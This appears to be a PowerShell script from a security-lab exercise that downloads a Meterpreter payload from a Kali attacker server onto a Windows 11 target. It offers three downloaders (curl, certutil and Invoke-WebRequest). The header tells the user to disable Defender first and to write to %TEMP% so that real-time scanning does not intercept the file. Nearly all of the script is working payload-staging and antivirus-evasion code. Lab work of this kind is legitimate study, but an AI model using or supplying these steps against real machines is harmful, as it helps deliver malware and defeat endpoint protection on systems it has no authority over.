<#
.SYNOPSIS
    Collection of methods for downloading files to a Windows machine from
    a remote host. Covers curl, certutil, and Invoke-WebRequest (PowerShell
    native). Useful when browsers are blocked, payloads are being intercepted,
    or you need reliable CLI-based file transfer in a lab or admin context.

.NOTES
    Author        : Chizitem Ibeneme
    Version       : 1.0
    Last Modified : 2026-03-28

.TESTED ON
    Systems Tested  : Windows 11 24H2 (Build 26100)
    PowerShell Ver. : 5.1+

.USE CASE
    Used in the OSSEC HIDS lab to transfer a Meterpreter payload (payload2.exe)
    from a Kali Linux HTTP server (192.168.64.8:8080) to the Windows 11 target.

    Key lesson: curl would fail with error (23) when writing to Desktop due to
    Defender's IOAV protection. Redirecting the output to %TEMP% (an exclusion-
    eligible path) resolved the write failure. certutil was also used as an
    alternative downloader when curl was producing empty/zeroed files.

.USAGE
    Disable Defender protections first (see 01-defender-antivirus), then
    run any of the methods below. Adjust REMOTE_URL and OUTPUT_PATH as needed.
    PS C:\> .\Download-File.ps1
#>

# =============================================================================
# CONFIGURATION — edit these before running
# =============================================================================

# The full URL of the file to download (IP:port/filename)
$REMOTE_URL = "http://192.168.64.8:8080/payload2.exe"

# Where to save the file locally.
# NOTE: Writing directly to Desktop may fail if Defender IOAV is active.
# Use $env:TEMP as a safer write destination in lab environments.
$OUTPUT_PATH = "$env:TEMP\payload2.exe"


# =============================================================================
# METHOD 1 — curl (built into Windows 10/11)
# Fastest option. Supports progress display and resume.
# Fails with error (23) if Defender intercepts the write mid-transfer.
# =============================================================================
Write-Host "`n[*] Method 1: curl" -ForegroundColor Cyan
curl $REMOTE_URL -o $OUTPUT_PATH


# =============================================================================
# METHOD 2 — certutil (legacy Windows built-in, always available)
# More reliable than curl in some environments. Downloads to a URL cache
# then copies to the output path. Useful when curl is blocked or failing.
# Note: certutil will return HTTP 404 if the file doesn't exist on the server.
# =============================================================================
Write-Host "`n[*] Method 2: certutil" -ForegroundColor Cyan
certutil -urlcache -split -f $REMOTE_URL $OUTPUT_PATH


# =============================================================================
# METHOD 3 — Invoke-WebRequest (PowerShell native)
# Native PS alternative. Supports -UseBasicParsing for environments where
# IE engine is not initialized. Good for scripted/automated downloads.
# =============================================================================
Write-Host "`n[*] Method 3: Invoke-WebRequest (PowerShell)" -ForegroundColor Cyan
Invoke-WebRequest -Uri $REMOTE_URL -OutFile $OUTPUT_PATH -UseBasicParsing


# =============================================================================
# VERIFY — confirm the file landed and check its size
# A healthy payload should match the size reported by the server.
# If the file is 0 bytes or unexpectedly small, Defender likely intercepted it.
# =============================================================================
Write-Host "`n[*] Verifying download:" -ForegroundColor Cyan
if (Test-Path $OUTPUT_PATH) {
    $size = (Get-Item $OUTPUT_PATH).Length
    Write-Host "[+] File found at $OUTPUT_PATH — Size: $size bytes" -ForegroundColor Green
    if ($size -eq 0) {
        Write-Host "[!] File is 0 bytes — Defender likely zeroed it. Disable IOAV and retry." -ForegroundColor Red
    }
} else {
    Write-Host "[-] File not found. Download may have failed." -ForegroundColor Red
}
